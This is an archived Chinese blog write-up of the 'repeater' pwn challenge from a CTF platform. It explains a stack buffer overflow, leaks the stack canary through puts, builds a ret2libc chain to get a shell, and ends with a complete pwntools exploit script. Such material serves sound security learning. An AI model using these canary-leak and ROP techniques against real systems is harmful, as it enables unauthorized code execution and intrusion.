---
title: 'pwn: repeater题解'
author: AlexD
blog_name: Alex
blog_url: https://alexdkfighter.github.io/
source_url: https://alexdkfighter.github.io/2026/11/03/pwn/repeater%E9%A2%98%E8%A7%A3
published_at: '2026-11-02'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF2平台
- pwn基础
- 新手入门
summary: '$CTF^2$ （原buuctf）平台上的题目，写了个wp，同步到博客 题目： repeater 分类： pwn 难度： hard 平台： $CTF^2$ 分析题目 从题目拿到的附件只有一个二进制文件repeater。 checksec发现
  12345Arch: amd64-64-littleRELRO: Partia...'
license: 版权归原作者所有
content_hash: sha256:0cfb723856185b1ef14c4d0cfcfdeeb8ee360a7b5717ccda56147b510475d8e5
---

> **原文标题**：pwn: repeater题解
> **作者 / 博客**：AlexD（[Alex](https://alexdkfighter.github.io/)）
> **原文链接**：<https://alexdkfighter.github.io/2026/11/03/pwn/repeater%E9%A2%98%E8%A7%A3>
> **发布日期**：2026-11-02 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

$CTF^2$ （原buuctf）平台上的题目，写了个wp，同步到博客

---

**题目：** repeater

**分类：** pwn

**难度：** hard

**平台：** $CTF^2$

---

0. 分析题目

从题目拿到的附件只有一个二进制文件repeater。

checksec发现

```shell
Arch:       amd64-64-little
RELRO:      Partial RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
```

有canary，无PIE

拉进ida分析，由于代码量少，可以容易看到漏洞点区域如下

```c
while ( !dword_60108C )
  {
    printf("What do you want me to repeat with you? Please enter it to me:");
    read(0, buf, 0x100u);
    puts(buf);
    printf("Do you want to continue?");
    __isoc99_scanf("%d", &dword_60108C);
    getchar();
  }
  dword_60108C = 0;
  puts("hah,you are so stupid!!!");
```

1. 确定漏洞及其利用方式

在代码中`read(0, buf, 0x100u);`，buf为0x30，溢出了0xd0字节，考虑栈溢出。

由于有canary，参考ida逆向的栈结构，写出

```python
payload = b'a'*0x28 + canary + b'a'*0x8 + backdoor
```

因此利用目的变为获取canary与构造backdoor部分。

2. canary泄露

以`payload = b'a'*0x29`测试。由于canary存在特性，第一个，即末尾为b’\x00’，此处覆盖的时候，覆盖了canary的末尾项b’\x00’。

`puts(buf);`此时将canary也识别为buf中的一部分，泄露了出来。

```sh
              _
__      _____| | ___ ___  _ __ ___   ___
\ \ /\ / / _ \ |/ __/ _ \| '_ ` _ \ / _ \
 \ V  V /  __/ | (_| (_) | | | | | |  __/
  \_/\_/ \___|_|\___\___/|_| |_| |_|\___|

haha,Human nature is a repeater.

What do you want me to repeat with you? Please enter it to me:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\xe9\x06\x80D-\xa6\x08\xc8\xdf\x0f\x8e\xfd\x7f
Do you want to continue?
```

由此获得canary。

```python
p.recvuntil('What do you want me to repeat with you? Please enter it to me:')
canary = b'\x00' + p.recvline().rstrip(b'\n')[0x29:0x30] #即提取末尾7位
```

3. 确定backdoor的构造

此处有了canary，其实已经变成了常规的栈溢出题目了。本人采取ret2libc的方式来解决最后的部分。

由于题目中没有libc本体，意味着我们需要泄露至少一个got表上的内容来确定靶机上使用的libc。

```python
payload = b'a' * 0x28 + canary + b'a'*8+ p64(pop_rdi) + p64(elf.got['puts']) + p64(elf.plt['puts']) + p64(main)
```

main为主函数地址，用于在泄露之后再次利用同一漏洞点，调用system。

```python
payload = b'a' * 0x28 + canary + b'a'*8+ p64(pop_rdi) + p64(bin_sh) + p64(system) + p64(main)
```

4. 整合代码

完整exp如下

```python
from pwn import *

context.terminal = ["tmux", "splitw", "-h"]
context(arch = 'amd64', os = 'linux')
p = process('./pwn')
#p = remote("e8b49b8d0f3de3e28f1f2ebf.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="e8b49b8d0f3de3e28f1f2ebf.tcp-ctf2.dasctf.com")
elf = ELF('./pwn')

'''
代码糖，用于缩短代码。继承自前辈的代码。
'''
s       = lambda data               :p.send(data)
sa      = lambda delim,data         :p.sendafter(delim, data)
sl      = lambda data               :p.sendline(data)
sla     = lambda delim,data         :p.sendlineafter(delim, data)
r       = lambda num                :p.recv(num)
ru      = lambda delims, drop=True  :p.recvuntil(delims, drop)
itr     = lambda                    :p.interactive()
uu32    = lambda data               :u32(data.ljust(4,b'\x00'))
uu64    = lambda data               :u64(data.ljust(8,b'\x00'))
leak    = lambda name,addr          :log.success('{} = {:#x}'.format(name, addr))
l64     = lambda      :u64(p.recvuntil("\x7f")[-6:].ljust(8,b"\x00"))
l32     = lambda      :u32(p.recvuntil("\xf7")[-4:].ljust(4,b"\x00"))

def lg(buf):
    log.success(f'\033[33m{buf}:{eval(buf):#x}\033[0m')

'''
exp主体
'''
main = 0x4007D9
pop_rdi = 0x0000000000400933 #ROPgadget获得
#泄露canary
payload = b'a' * 0x29
s(payload)
ru('What do you want me to repeat with you? Please enter it to me:')
canary = b'\x00' + p.recvline().rstrip(b'\n')[0x29:0x30]
print("canary = ",canary)#canary不是地址，上面定义的lg是专门给地址用的
sl('0')#继续漏洞点
#执行libc泄露
payload = b'a' * 0x28 + canary + b'a'*8+ p64(pop_rdi) + p64(elf.got['puts']) + p64(elf.plt['puts']) + p64(main)
s(payload)
sl('1')#退出函数以执行栈溢出之后的函数。
ru('stupid!!!\n')
puts = u64(p.recvline().rstrip().ljust(8, b'\x00'))
lg("puts")
base = puts - 0x6f6a0
lg("base")
bin_sh = base + 0x18ce57
system = base + 0x453a0
#执行system("/bin/sh")来get_shell
payload = b'a' * 0x28 + canary + b'a'*8+ p64(pop_rdi) + p64(bin_sh) + p64(system) + p64(main)
s(payload)
sl('1')#同上，退出函数以执行溢出覆盖的部分

p.interactive()
```
